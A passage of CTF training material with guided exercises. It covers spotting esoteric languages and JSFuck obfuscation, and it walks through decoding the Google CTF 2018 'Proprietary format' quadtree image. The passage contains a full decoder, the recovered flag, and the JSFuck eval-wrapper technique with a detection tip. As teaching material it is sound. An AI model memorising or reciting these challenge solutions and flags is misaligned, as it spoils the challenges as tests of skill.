        elif c == '+': tape[p] = (tape[p]+1) % 256
        elif c == '-': tape[p] = (tape[p]-1) % 256
        elif c == '.': out.append(tape[p])
        elif c == ',':
            tape[p] = inp[ip] if ip < len(inp) else 0; ip += 1
        elif c == '[' and tape[p] == 0: pc = jump[pc]
        elif c == ']' and tape[p] != 0: pc = jump[pc]
        pc += 1; steps += 1
    return bytes(out), steps
if __name__ == "__main__":
    o, s = run(sys.argv[1]); print(repr(o), "steps=%d" % s)
EOF
python3 bf.py '-[----->+<]>++.--.'
```

Observed output: `b'53' steps=468`

> [!question] Faded Step  
> The first two output bytes are `0x35 0x33`.
>
> 1. What layer are they, and what is your next experiment?
> 2. Why is one more experiment needed before you trust that answer?
>
> > [!check]- Answer & Why  
> > `0x35` and `0x33` are the ASCII characters `5` and `3`. They are hex digits, so the program is emitting *text that looks like hex*, which is consistent with the writeup's account.
> >
> > Next experiment: run the whole program and check that the output uses only `0-9a-f` and has even length. Then hex-decode it and apply the same charset check to the result. The hex pair `53` would decode to `S`, a character Base64 uses, but a single byte cannot establish a Base64 layer. I only ran 18 characters, so I cannot assert the full output. The general rule is that an interpreter's output is a new artifact, and you triage it from step 1 again.

#### Faded step 2: the wrong hypothesis (HSCTF 6 "Verbose")

The writeups describe a file containing only `()[]+!`, which decoded to JavaScript that assigned the flag to a variable (ctftime writeup 15605). The tempting wrong hypothesis is **"six strange symbols, so an unknown esolang needing its own interpreter."** The evidence that kills it comes from the JSFuck README's identities, which are plain JavaScript expressions (aemkei/jsfuck). [ctftime](https://ctftime.org/writeup/15605)[github](https://github.com/aemkei/jsfuck)

```bash
# Same container; Node v22.23.5. Identities are from the JSFuck README, not from the challenge file.
cd /tmp
printf '%s' '(![]+[])[+[]]' > jf.js
node --check jf.js; echo "rc=$?"
node -e 'console.log(JSON.stringify([ +[]+[], ([][[]]+[]), (![]+[])[+[]], (![]+[]) ]))'
node -e 'const f=[]["filter"]["constructor"]("return 1+1"); console.log(typeof f, String(f).replace(/\n/g," "), f())'
```

Observed output:

```text
rc=0
["0","undefined","f","false"]
function function anonymous( ) { return 1+1 } 2
```

> [!question] Faded Step
>
> 1. Which result kills "unknown esolang", and what do you run instead of an esolang interpreter?
> 2. The third line shows the wrapper the JSFuck README lists, in plain form. How do you read what a JSFuck program will do **without running it**?
>
> > [!check]- Answer & Why  
> > `node --check` exits 0, so every symbol is a legal JavaScript token, and the identities evaluate to ordinary strings (`"f"`, `"false"`). The "interpreter" is the JavaScript runtime you already have. The unusual symbols were an obfuscation of a mainstream language.
> >
> > The README's `eval` form is `[]["filter"]["constructor"]( CODE )()`. The `constructor` call builds a function from text, and the trailing `()` runs it. The third line shows this: before `()` you hold a function whose source prints as text, and calling it runs the code. Evaluate the program *without* the final call, in a disposable container with no network, and print the function's source.
>
> **Defensive signature.** A long run made only of `[]()!+` marks JSFuck-style obfuscation. An alphabet-ratio scan flags it, and defenders should treat it as equivalent to `eval`.

#### Misconception repair

| Misconception | Why it fails | Replace it with |
| --- | --- | --- |
| "I must understand the whole language by hand." | The Eso Tape team's hand-derived rules stalled at `IW ILOV`. The step that worked was identification plus finishing an interpreter. | Match the fingerprint, read the spec, and let the interpreter carry the semantics. You may still read a spec to build one. You do not rediscover the language. |
| "Unusual symbols mean an esolang." | The six `()[]+!` characters were JavaScript, and Node accepted them with no esolang tooling. | Ask mainstream parsers first. A pass is strong evidence for obfuscated mainstream code. A fail counts only against that parser. |

#### The golfing-language density cue

The restricted-alphabet fingerprint has a mirror image. The cue is **a short file with a large alphabet**: few characters, many distinct symbols, no words, no multi-character names, and a challenge text that promises far more behavior than the file seems to hold. Golfing languages are built to win code-golf contests with the fewest bytes (05AB1E README), and in languages such as Vyxal, 05AB1E, Jelly and Husk each command is one character or byte (NaNoGenMo issue by Vyxal's author). Some use characters outside ASCII (Code Golf community guide). For example, 05AB1E reads files as UTF-8 unless run with its own encoding flag (05AB1E README). [github.com +3](https://www.github.com/Adriandmen/05AB1E)

|  | Short program | Long program |
| --- | --- | --- |
| **Few distinct symbols** | rare: a tiny esolang snippet | restricted-alphabet fingerprint (Brainfuck, TapeBagel, JSFuck) |
| **Many distinct symbols** | golfing density cue | ordinary or minified mainstream source |

[Inference] The thresholds are my heuristic ("few" means about 10 or fewer, "many" means dozens), not published constants.

**Gap in the evidence.** I did not find a retired public CTF challenge in a golfing language while researching this unit. The cue is taught from the languages' own documentation, not from a solved challenge. Treat it as a hypothesis generator, and confirm any identification by finding an interpreter that runs the file.

### Exit Check (Production & Transfer)

> [!question] Exit Check 1: causal explanation  
> In your own words, explain why the procedure runs the parser check (step 2) *before* the esolang lookup (step 3). Then name the evidence from this unit that justifies the order.
>
> > [!check]- Answer & Why  
> > The parser check costs about a minute and answers a yes/no question that decides which family you are in. If a mainstream runtime accepts the file, the interpreter is already installed and a lookup would waste 20 minutes. If it fails, you have eliminated H4 and can look up the fingerprint.
> >
> > The evidence is the HSCTF 6 case, where a six-symbol file was JavaScript and Node accepted it. In the Eso Tape case, both parsers rejecting the file raised the esolang hypothesis. In both cases the experiment was chosen by how many hypotheses it removes per minute.

> [!question] Exit Check 2: transfer to a binary  
> In RaRCTF 2021 "boring-flag-runner", a teammate identified the binary as a virtual machine emulating Brainfuck (ctftime writeup 29757). You now meet a stripped ELF that you suspect is such a VM. `file` says "ELF" and `strings` shows no language name.
>
> 1. What fingerprint do you look for in static triage (CTF08), and where is it now?
> 2. What does "interpreter substitution" mean here?  
>    [ctftime](https://ctftime.org/writeup/29757)
>
> > [!check]- Answer & Why  
> > The alphabet fingerprint moves from the input file into the program's logic. Look for a dispatch over **eight** operations, a byte-array tape with a pointer, and a step that matches `[` to `]`. That is the Brainfuck machine's skeleton. These details go beyond what the writeup excerpt states, so treat them as a hypothesis to verify in a disassembler [Inference].
> >
> > The binary is already an interpreter, so substitution means extracting the program it runs and executing it on your own interpreter, or instrumenting the VM's tape. A skeleton that does not match the eight-operation shape is evidence that the VM is a different language, which sends you back to lookup.

> [!question] Exit Check 3: golfing pattern (hypothetical, no archived challenge exists in this unit)  
> A file has about 40 characters, dozens of distinct symbols including non-ASCII ones, and the challenge says it prints a long text. Name your first two hypotheses and the experiment that separates them cheapest.
>
> > [!check]- Answer & Why  
> > First hypothesis: a golfing language (density cue). Second: a mainstream language's compressed form or an encoding (the ch02.it01 chain). The cheapest separator is a charset-and-magic-byte pass. If the symbols fall in a known encoding's alphabet or a magic number appears, you are in the chain case. If not, look up the glyph set against golfing-language code pages and run candidates in a sandboxed online or local interpreter. Either path takes minutes, whereas guessing semantics by hand risks dead ends.

### Retention Anchors

**Core primitives**

- A restricted-alphabet fingerprint is the symbol set, the length and the line layout (7 symbols, line-structured, `file` says ASCII text).
- The density cue is a short file with a large alphabet, which suggests a golfing language.
- Interpreter substitution means finding or building an interpreter instead of tracing by hand. The order is identify and run, then identify and write a minimal one, then infer from statistics.

**Causal edges**

- A small alphabet kills encoding and crypto hypotheses (7 symbols against 64; 2.35 against about 6.00 bits per character).
- A parser failure removes the mainstream hypothesis only for that parser. A parser pass indicates obfuscation, not an esolang.
- Hand tracing stalls because each opcode is a guess you cannot check, while identification supplies the whole spec at once.
- Interpreter output is a new artifact, so re-run triage on it (Mind Boggle: Brainfuck, then hex, then Base64).

**Boundary conditions**

- Turing-completeness is the only guarantee, so verify behavior by running, and expect cell width, tape edges and input handling to vary between interpreters.
- Run unknown programs and JSFuck-style evaluation only in a disposable no-network container.
- Stop and re-triage after two dead ends or at the timeboxes on the procedure card.
- The golfing cue has no solved CTF example here, so it is unverified in practice.

Next unit: ch02.it03, custom or undocumented formats.

## Custom or Undocumented Formats: Differential Analysis Against a Known-Good Sample

## Custom or Undocumented Formats: Differential Analysis Against a Known-Good Sample

### Advance Organizer

**Goal.** Given a file that fits no known category, you will write a short list of structural hypotheses, run the cheapest experiment that tells them apart, and recover the layout with no more than two dead ends.

**Refresher (ch02.it01).** Character set, structure and magic bytes (the identifying bytes at the start of a file) are evidence about which layers a file has.

**Use this procedure when** both are true:

1. You have a file that your tools cannot identify.
2. You can get the genuine program or service to produce files from input **you** choose, or you already hold samples whose content you know.

**Terms used below**

| Term | Meaning |
| --- | --- |
| byte / offset | One 8-bit value / its position in the file, counted from 0 |
| hex | Base-16 notation. One byte is two digits, `00` to `ff` |
| little-endian | A multi-byte number stored low byte first: `58 02 00 00` is `0x258` = 600 |
| pixel, RGB | One picture dot, stored as red, green and blue bytes |
| PPM (`P6`) | A very simple image file: a short text header, then raw RGB bytes |
| flags byte | A byte whose individual bits act as on/off switches (`01`, `02`, `04`, `08`) |

**The three new ideas**

- **Known-good baseline construction:** build a tiny input whose every property you know, and have the genuine converter encode it.
- **Differential byte comparison:** compare two outputs position by position, after changing one property of the input.
- **Field-boundary inference:** from which bytes moved, decide where one field (a run of bytes with one job) ends and the next begins.

**Timebox (novice estimate):** 90 minutes: setup and triage 15, header 15, body records 35, decoder 25.

> [!question] Entry Prediction  
> A file called `flag.ctf` begins with `47 43 54 46` (ASCII `GCTF`), then width 600 and height 400. The next bytes are `03 00 00 00`. A teammate says: "That is run-length encoding, records of `[count][3 colour bytes]`. Let's write the decoder."
>
> If the teammate is right, what should differ between the encodings of a one-colour 4×4 image and a one-colour 8×8 image? What would you do before writing any decoder?

> [!check]- Answer & Why  
> Run-length encoding stores "this colour, repeated N times". A 4×4 image has 16 pixels and an 8×8 image has 64, so a count byte should read `0x10` in one and `0x40` in the other.
>
> Make both files and compare them before writing code. A decoder built on a guess fails in ways that do not say which part of the guess was wrong. Two tiny files test the guess directly.

### Conceptual Why + Worked Example

#### Why this works

A converter is a fixed rule that turns input properties into output bytes. If you change **one** property and some bytes change, those bytes depend on that property. You learn this without knowing anything else about the format.

```mermaid
flowchart TD
    A[Unknown file] --> B[Triage and list hypotheses]
    B --> C[Pick the experiment that splits them]
    C --> D[Build two baselines differing in one property]
    D --> E{What does the byte comparison show?}
    E -->|Few bytes move| F[Record the field and its evidence]
    E -->|Nothing moves| G[Make the change larger]
    E -->|Almost everything moves| H[Stop and re-triage]
    G --> D
    F --> I{Parser consumes the real file exactly?}
    I -->|No| B
    I -->|Yes| J[Decode]
```

#### The artifact

**Google CTF 2018 Quals, "Proprietary format"** (retired, publicly archived). According to public writeups, players received `flag.ctf` plus a service at `proprietary.ctfcompetition.com:1337` that converted any `P6` image they sent into the custom format.

> **FREE EQUIVALENT (labelled substitute).** This unit does not use the old service. Instead you compile the archived converter source on your own machine. My build re-encoded the organisers' source image into a file byte-identical to `flag.ctf`.

**Sealed-box rule:** do not open `encoder.c`, `decoder.c`, `README.md` or `flag.ppm` until you finish. They give away the format or the flag.

**Environment note.** Every output below was observed on **Ubuntu 24.04.5**, which is Debian-derived. It is **not** a Debian or Kali image, and I have not verified these commands on either one. Each block lists the versions used.

#### Step 0: Setup

Env: Ubuntu 24.04.5 · git `1:2.43.0-1ubuntu7.4` · gcc `13.3.0-6ubuntu2~24.04.1` · coreutils `9.4-3ubuntu6.3`

```bash
git clone -q --depth 1 --filter=blob:none --sparse https://github.com/google/google-ctf.git
git -C google-ctf sparse-checkout set 2018/quals/re-proprietary
mkdir lab
cp google-ctf/2018/quals/re-proprietary/attachments/flag.ctf lab/
gcc -O0 -o lab/ctfconv google-ctf/2018/quals/re-proprietary/challenge/encoder.c
cd lab
sha256sum flag.ctf
```

Observed (repository commit `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`):

```text
efacdd0aba007ac7fe505c0e4d41c7ab32db09808beb6f5775407f238b20495e  flag.ctf
```

#### Step 1: Triage the artifact

**Trigger:** a file with no recognised type, plus a converter you can feed.

Env: Ubuntu 24.04.5 · file `1:5.45-3build1` · coreutils `9.4` · Python `3.13.18`

```bash
file flag.ctf
od -A d -t x1 -N 32 flag.ctf    # -A d: decimal offsets, -t x1: one hex byte each
python3 -c 'import math,collections,zlib
d=open("flag.ctf","rb").read(); c=collections.Counter(d)
print("raw RGB would be", 12+600*400*3, "| actual", len(d))
print("4-byte records in body:", (len(d)-12)/4)
print("entropy bits/byte:", round(-sum(n/len(d)*math.log2(n/len(d)) for n in c.values()),3))
print("zlib -9 size:", len(zlib.compress(d,9)))'
```

Observed:

```text
flag.ctf: data
0000000 47 43 54 46 58 02 00 00 90 01 00 00 03 00 00 00
0000016 0f 0f 0f 0f 0f 0f 04 cb 49 ca 0d cc 47 c9 04 cc
0000032
raw RGB would be 720012 | actual 77738
4-byte records in body: 19431.5
entropy bits/byte: 6.859
zlib -9 size: 63020
```

The magic `GCTF` names the file but, unlike a registered magic from ch02.it01, tells you nothing about its structure. The 600 and 400 after it look like picture dimensions, but that is still a guess.

**Alternatives rejected as a first move**

| Alternative | Why not now |
| --- | --- |
| Search for tools or a specification for `GCTF` | The format is private to the challenge |
| Run signature-carving tools (which hunt for known file types inside a file) | They find registered signatures, and the question here is a private layout |
| Reverse-engineer the converter (CTF08 skills) | The original players had a service, not the program. It is also slower than making two images |
| Write a decoder from what the dump "looks like" | Nothing would tell you which assumption failed |

#### Step 2: The hypothesis set

| Hypothesis | Dimension | If true, expect | Status after triage |
| --- | --- | --- | --- |
| H1: header + raw pixels | representation | $600 \times 400 \times 3 + 12 = 720012$ bytes | **Dead.** File is 77738 |
| H2: header + general-purpose compressor (zlib, gzip) | encoding | Compressor framing; little left to squeeze | Doubtful [Inference]: no familiar framing at offset 12, and it still shrinks 19% |
| H3: run-length records `[count][colour]` | representation | Count grows with the number of equal pixels | Open |
| H4: some other picture layout whose records depend on content | representation / semantics | Output structure changes when picture content changes | Open |

**State** and **timing** have no supporting signal: you hold a static file. Park them; they are not disproved.

The `19431.5` is a free clue. The body is not a whole number of 4-byte records, so either some records have another size or there is extra data. Log it as an open item.

**Choose the experiment.** One-colour images at two sizes split H3 from the rest, and their tiny size also shows whether any compressor framing exists. One short experiment can eliminate two hypotheses.

#### Step 3: Build the known-good baseline

"Known-good" means the genuine converter produced it from content you chose. A file you typed by hand to match your theory is not known-good.

Make the baseline small, one colour, with three **different** channel values (`aa`, `55`, `11`) so you can recognise each wherever it lands. Save this as `mk.py` in `lab/`:

```python
#!/usr/bin/env python3
"""usage: mk.py NAME WIDTH HEIGHT BASE [X,Y,W,H,COLOUR ...]   (COLOUR = RRGGBB hex)"""
import sys
name, w, h = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
px = [[bytes.fromhex(sys.argv[4])] * w for _ in range(h)]
for spec in sys.argv[5:]:
    x, y, rw, rh, col = spec.split(",")
    for j in range(int(y), int(y) + int(rh)):
        for i in range(int(x), int(x) + int(rw)):
            px[j][i] = bytes.fromhex(col)
with open(name + ".ppm", "wb") as f:
    f.write(b"P6\n%d %d\n255\n" % (w, h) + b"".join(b"".join(r) for r in px))
```

Env: Ubuntu 24.04.5 · bash · Python `3.13.18` · coreutils `9.4`. This defines a helper and prints nothing:

```bash
run() { python3 mk.py "$@" && ./ctfconv < "$1.ppm" > "$1.ctf" && od -A d -t x1 "$1.ctf"; }
```

#### Step 4: Experiment 1, size (the failed path)

Env: Ubuntu 24.04.5 · diffutils `1:3.10-1ubuntu0.1` (`cmp`) · coreutils `9.4`

```bash
run solid4 4 4 aa5511
run solid8 8 8 aa5511
cmp -l solid4.ctf solid8.ctf
```

Observed:

```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 00 11 55 aa
0000016
0000000 47 43 54 46 08 00 00 00 08 00 00 00 00 11 55 aa
0000016
 5   4  10
 9   4  10
```

**Read `cmp -l` carefully.** Its positions start at **1** and its values are **octal** (base 8). So `5 4 10` means offset 4 changed from 4 to 8.

- Only offsets 4 and 8 changed. They hold the two dimensions.
- The body `00 11 55 aa` is identical for 16 and 64 pixels.

> **Wrong hypothesis: H3, run-length encoding.**  
> **Evidence that kills it:** the supposed count byte at offset 12 stays `00` while the pixel count quadruples.  
> **Misconception corrected:** "a record layout that looks plausible in the dump is a field map." A look is a hypothesis; only a change in input tests it.  
> **Dead ends used: 1 of 2.**

H2 also falls for these outputs: your colour bytes sit in the body in plain view. You also made this comparison without knowing the format, so differential analysis does **not** require knowing it first.

To learn which dimension comes first, use unequal sides:

Env: as above

```bash
python3 mk.py wide 8 4 aa5511 && ./ctfconv < wide.ppm > wide.ctf && od -A d -t x1 -N 12 wide.ctf
```

```text
0000000 47 43 54 46 08 00 00 00 04 00 00 00
0000012
```

Offset 4 is width, offset 8 is height. **You can trust these now**, with the body still unsolved. A format does not have to be fully reversed before any field can be used; each field needs its own evidence.

#### Step 5: Experiment 2, colour order

Env: as above

```bash
run red 4 4 bb5511;  cmp -l solid4.ctf red.ctf
run blue 4 4 aa5599; cmp -l solid4.ctf blue.ctf
```

Observed:

```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 00 11 55 bb
0000016
16 252 273
0000000 47 43 54 46 04 00 00 00 04 00 00 00 00 99 55 aa
0000016
14  21 231
```

Changing red moved offset 15. Changing blue moved offset 13. The colour is stored **B, G, R**, with green at offset 14. The boundary between offset 12 and the colour is now visible: offset 12 ignored every colour change.

#### Step 6: Experiment 3, what is offset 12?

Change the picture's content: paint one 2×2 quarter a second colour, first top-right (`tr`), then bottom-right (`br`). The arguments are `x,y,width,height,colour`.

Env: as above

```bash
run tr 4 4 aa5511 2,0,2,2,2266ee
run br 4 4 aa5511 2,2,2,2,2266ee
cmp -l tr.ctf br.ctf
```

Observed:

```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 02 11 55 aa
0000016 00 ee 66 22
0000020
0000000 47 43 54 46 04 00 00 00 04 00 00 00 08 11 55 aa
0000016 00 ee 66 22
0000020
13   2  10
```

**Inference chain**

1. Painting a quarter turned offset 12 from `00` into `02` and appended four bytes.
2. Those four bytes are `00` plus your new colour in B, G, R order. So they are a second record of the same shape.
3. Moving the quarter changed **only** offset 12, from `02` to `08`. So offset 12 says *where*, and the appended record says *what*.
4. Both values are single bits. Offset 12 is a flags byte: each set bit means "this quarter has its own record next".

```mermaid
flowchart LR
    M["0-3: GCTF"] --> W["4-7: width"] --> H["8-11: height"] --> F["12: flags 02"] --> C["13-15: base colour B G R"] --> F2["16: flags 00"] --> C2["17-19: quarter colour B G R"]
    F -. "bit 02 announces" .-> F2
```

*Layout of `tr.ctf`.*

| Field | Evidence | Status |
| --- | --- | --- |
| Magic, width, height | Size experiments | Confirmed |
| Colour order B, G, R | Red and blue changes | Confirmed |
| Flags bit `02` = top-right, `08` = bottom-right | `tr`, `br` | Confirmed |
| Other flag bits; order of several child records | None yet | Open |
| Why the body is not a multiple of 4 | None yet | Open |

### Faded Example

> [!question] Fill in the missing steps  
> Predict first, then run.
>
> **Step A.** Paint only the bottom-left quarter. What value do you expect at offset 12?  
> `run bl 4 4 aa5511 0,2,2,2,2266ee`
>
> **Step B.** Paint top-right `2266ee` **and** bottom-left `33cc44`. What are the flags byte and the total file length?
>
> **Step C.** Why must the two quarters get *different* colours? What are you trying to learn?  
> `run two 4 4 aa5511 2,0,2,2,2266ee 0,2,2,2,33cc44`

> [!check]- Answer & Why  
> **A.** `04`. Reading the quarters as top-left, top-right, bottom-left, bottom-right gives bits `01`, `02`, `04`, `08`. Your two confirmed values fit this pattern, but `04` was only [Inference] until you ran it. Observed:
>
> 
>
```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 04 11 55 aa
0000016 00 ee 66 22
0000020
```
>
> **B.** Flags `06` (`02` + `04`), length 24: header 12, base record 4, two child records of 4.
>
> **C.** Different colours reveal the **order** of the child records. With identical colours, both orders give identical bytes, so the experiment could not discriminate. Observed:
>
> 
>
```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 06 11 55 aa
0000016 00 ee 66 22 00 44 cc 33
0000024
```
>
> `ee 66 22` (top-right) comes before `44 cc 33` (bottom-left): the lower bit's record is written first.

### Boundary Conditions & Failure Modes

#### 1. "No difference" does not mean "no field"

Env: Ubuntu 24.04.5 · Python `3.13.18` · coreutils `9.4`

```bash
run near31 4 4 aa5511 2,0,2,2,aa5530
run near32 4 4 aa5511 2,0,2,2,aa5531
```

```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 00 11 55 aa
0000016
0000000 47 43 54 46 04 00 00 00 04 00 00 00 02 11 55 aa
0000016 00 31 55 aa
0000020
```

A blue difference of 31 vanished; 32 survived. The converter is **lossy**: it merges similar colours and throws detail away. After solving, you can confirm in the source a squared-distance limit of 1000 ($31^2 = 961$, $32^2 = 1024$). Use strongly contrasting colours in baselines.

#### 2. Hidden padding

A one-colour 3×3 image produces **49 bytes**, not 16. The full 8×4 output shows why:

Env: as above

```bash
od -A d -t x1 wide.ctf
```

```text
0000000 47 43 54 46 08 00 00 00 04 00 00 00 0c 11 55 aa
0000016 00 00 00 00 00 00 00 00
0000024
```

Flags `0c` announce two black bottom quarters that you never painted. The converter works on a square canvas and fills the area outside the picture with black. [Inference] The side is the smallest power of two that holds both dimensions. Baselines with other shapes mix padding effects into your diff.

#### 3. Insertions shift everything after them

Env: Ubuntu 24.04.5 · diffutils `3.10` · coreutils `9.4`

```bash
run one 4 4 aa5511 3,0,1,1,2266ee     # a single pixel, top-right corner
cmp -l tr.ctf one.ctf
```

```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 02 11 55 aa
0000016 02 11 55 aa 00 ee 66 22
0000024
cmp: EOF on tr.ctf after byte 20
17   0   2
18 356  21
19 146 125
20  42 252
```

`cmp` reports four altered bytes, but really one record `02 11 55 aa` was **inserted** and `00 ee 66 22` slid along. Read both dumps side by side whenever lengths differ. This output also shows that records nest: a child can announce its own children, written immediately after it.

#### 4. Where the procedure does not apply

If you cannot produce samples or obtain any with known content, there is nothing to compare against. Return to triage: look for a shipped program to analyse statically, or other files made by the same tool.

**Stop and re-triage if any of these happen:**

- Encoding the same input twice gives different bytes, and you cannot say which bytes vary on their own.
- Two small, one-property changes in a row alter most of the body (suspect compression or encryption).
- You have used two dead ends.
- You reach 90 minutes without a confirmed body record.

#### Defensive signature

You can now detect this format in a file collection.

Env: Ubuntu 24.04.5 · file `5.45`

```bash
printf '%s\n' '0   string  GCTF  GCTF custom image' '>4  lelong  x     \b, width %d' '>8  lelong  x     \b, height %d' > gctf.magic
file -m gctf.magic flag.ctf tr.ctf
```

```text
flag.ctf: GCTF custom image, width 600, height 400
tr.ctf:   GCTF custom image, width 4, height 4
```

On the service side, a burst of tiny, nearly identical uploads from one client is a reasonable sign that someone is mapping the converter [Inference]. It is a heuristic, not proof.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted problem: finish the solve  
> Your model so far is "every record is `flags B G R`, followed by one child per set bit". Save it as `draft.py`:
>
> 
>
```python
import sys
d = open(sys.argv[1], "rb").read()
pos = 12
def node():
    global pos
    at, mask = pos, d[pos]
    if mask > 15:
        sys.exit(f"offset {at}: 0x{mask:02x} is not a 4-bit mask -> grammar wrong")
    pos += 4
    for bit in range(4):
        if mask >> bit & 1:
            node()
node()
print(f"consumed {pos} of {len(d)} bytes")
```
>
> Env: Ubuntu 24.04.5 · Python `3.13.18`. `python3 draft.py flag.ctf` printed:
>
> 
>
```text
offset 24: 0x49 is not a 4-bit mask -> grammar wrong
```
>
> That is dead end 2, so the next model must come from a baseline, not a guess. Build a 4×4 one-pixel checkerboard:
>
> 
>
```bash
run check4 4 4 aa5511 $(for y in 0 1 2 3; do for x in 0 1 2 3; do (( (x+y)%2 )) && echo "$x,$y,1,1,2266ee"; done; done)
```
>
> 
>
```text
0000000 47 43 54 46 04 00 00 00 04 00 00 00 0f 06 11 55
0000016 aa 00 ee 66 22 00 ee 66 22 06 11 55 aa 00 ee 66
0000032 22 00 ee 66 22 06 11 55 aa 00 ee 66 22 00 ee 66
0000048 22 06 11 55 aa 00 ee 66 22 00 ee 66 22
0000061
```
>
> 1. Which record breaks your model, and what is the corrected rule?
> 2. Write a decoder to PPM. What single test shows your rules fit `flag.ctf`?

> [!check]- Answer & Why  
> **1. A record with flags `0f` has no colour.** At offset 12, `0f` is followed immediately by `06 11 55 aa`, which is a complete record (flags `06`, base colour). All four quarters have their own records, so a parent colour would paint nothing. After offset 12 come four groups of 12 bytes: $12 + 1 + 4 \times 12 = 61$, which matches exactly. Records are therefore 1 or 4 bytes, which explains the `19431.5`.
>
> This layout, a square split into quarters again and again, is commonly called a **quadtree**.
>
> **2.** Save as `decode.py`:
>
> 
>
```python
import struct, sys
d = open(sys.argv[1], "rb").read()
magic, w, h = struct.unpack_from("<4sII", d, 0)
assert magic == b"GCTF" and 0 < w <= 2048 and 0 < h <= 2048
side = 1
while side < max(w, h):
    side *= 2
img = bytearray(w * h * 3)
pos = 12
def node(x, y, size):
    global pos
    mask = d[pos]; pos += 1
    assert mask <= 15, f"bad mask 0x{mask:02x} at offset {pos-1}"
    if mask != 0x0F:                          # 0x0F records carry no colour
        bgr = d[pos:pos+3]; pos += 3
        for j in range(y, min(y + size, h)):  # clip the padded canvas
            for i in range(x, min(x + size, w)):
                img[(j*w+i)*3:(j*w+i)*3+3] = bgr[::-1]
    half = size // 2
    for bit in range(4):                      # TL, TR, BL, BR
        if mask >> bit & 1:
            assert half > 0, "child below one pixel"
            node(x + (bit & 1) * half, y + (bit >> 1) * half, half)
node(0, 0, side)
print(f"{w}x{h}, canvas {side}, consumed {pos} of {len(d)} bytes")
open(sys.argv[2], "wb").write(b"P6\n%d %d\n255\n" % (w, h) + img)
```
>
> Env: Ubuntu 24.04.5 · Python `3.13.18` · ImageMagick `6.9.12-98` (`convert`) · coreutils `9.4`
>
> 
>
```bash
python3 decode.py flag.ctf flag.ppm
sha256sum flag.ppm
convert flag.ppm flag.png
```
>
> 
>
```text
600x400, canvas 1024, consumed 77738 of 77738 bytes
bae68b68edb66f1e7288dc6fbb4ae7ee63a19957cb3e18653c7ed59983efa816  flag.ppm
```
>
> Open `flag.png`. The picture reads `CTF{P1c4Ss0_woU1d_B3_pr0UD}`.
>
> **The test is exact consumption:** a wrong record length drifts out of step, so it would be very unlikely to finish on the last byte. I also decoded `solid3`, `solid4`, `tr`, `two`, `one` and `check4`; each gave pixels identical to its input.
>
> **A test that misleads here:** re-encoding `flag.ppm` with `ctfconv` gave 70911 bytes, not 77738. For a lossy converter, do not require the round trip to reproduce the file.

> [!question] Transfer: a new "unknown" format  
> Pretend you do not recognise these. A tool compressed three inputs.
>
> Env: Ubuntu 24.04.5 · gzip `1.12` · coreutils `9.4`
>
> 
>
```bash
for s in AAAA AAAAAAAA BBBB; do echo "# $s"; printf $s | gzip -n | od -A d -t x1; done
```
>
> 
>
```text
# AAAA
0000000 1f 8b 08 00 00 00 00 00 00 03 73 74 74 74 04 00
0000016 f1 08 0d 9b 04 00 00 00
0000024
# AAAAAAAA
0000000 1f 8b 08 00 00 00 00 00 00 03 73 74 84 00 00 0a
0000016 1c b7 79 08 00 00 00
0000023
# BBBB
0000000 1f 8b 08 00 00 00 00 00 00 03 73 72 72 72 02 00
0000016 3f 1b da 39 04 00 00 00
0000024
```
>
> Which fields can you infer? Which region should you **not** read position by position? What would you test next?

> [!check]- Answer & Why
>
| Region | Inference | Why |
| --- | --- | --- |
| First 10 bytes | Fixed header for these runs | Never moved |
| Last 4 bytes | Input length, little-endian | 4, 8, 4 tracks length and ignores content |
| The 4 before those | Checksum (a short number computed from the content) [Inference from the diff alone] | All four differ whenever content differs |
| Middle | Compressed body | Its length changes and its bytes do not line up with input positions |
>
> Locate the trailing fields **from the end**, because the body length varies. Do not map the middle byte by byte.
>
> Next experiment: compute a common checksum and see whether it matches.
>
> Env: Ubuntu 24.04.5 · Python `3.13.18`
>
> 
>
```bash
python3 -c 'import zlib; print(zlib.crc32(b"AAAA").to_bytes(4,"little").hex(" "))'
```
>
> 
>
```text
f1 08 0d 9b
```
>
> It matches. This is gzip, whose specification (RFC 1952) ends each member with a CRC-32 and the input length. The lesson: differential analysis can find fields around a compressed body even when the body itself resists it. `-n` keeps the file name and timestamp out, so that they do not add changes of their own.

### Retention Anchors

**Decision triggers**

| You see | You do |
| --- | --- |
| `data` from `file`, and you can feed the converter | Build the smallest baseline |
| A tempting record layout in the dump | Name the input change that would disprove it |
| An experiment with identical output | Increase the contrast of the change before concluding anything |
| Output lengths differ | Look for an insertion before reading the `cmp` list |
| Your parser drifts or hits an impossible value | Build a baseline that forces the unexplained case |

**Invariants**

- Change one property per comparison.
- Every field in your notes has evidence and a status: confirmed, inferred or open.
- A confirmed field is usable even while others are open.
- The decoder must consume the real file exactly.

**Common error traps**

- `cmp -l` counts from 1 and prints octal; `od -A d` offsets count from 0.
- Identical colours in two regions hide record order.
- Lossy converters hide small changes.
- Padding adds records you did not cause.
- A flag value can change a record's **length**, so test the extreme case where every bit is set.

**One-line procedure:** triage → hypotheses across dimensions → splitting experiment → baseline pair → compare → record the field → parse the whole file.

**Sources:** [Google CTF archive, re-proprietary](https://github.com/google/google-ctf/tree/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2018/quals/re-proprietary) · [CTFtime writeup 10335](https://ctftime.org/writeup/10335) · [Vero's writeup](https://blog.vero.site/post/proprietary-format) (both writeups are spoilers) · [RFC 1952](https://www.rfc-editor.org/rfc/rfc1952)

## Failed Path: When Encoding Looks Like Crypto

## Failed Path: When Encoding Looks Like Crypto

**Wrong hypothesis:** "This blob is ciphertext. I need the key."

**Artifact:** picoCTF 2021 *Transformation*, a retired Reverse Engineering challenge worth 20 points. The player gets a file `enc` that looks like a short run of unrelated CJK (Chinese/Japanese/Korean) characters, plus a one-line snippet that packs every two characters of the flag into one Unicode character. A player who files this under "crypto" starts hunting for a key, running frequency counts on it, or looking for a cipher name. Dead end 1 of your budget of two. [github](https://p4wnda.github.io/picoCTF-transformation)

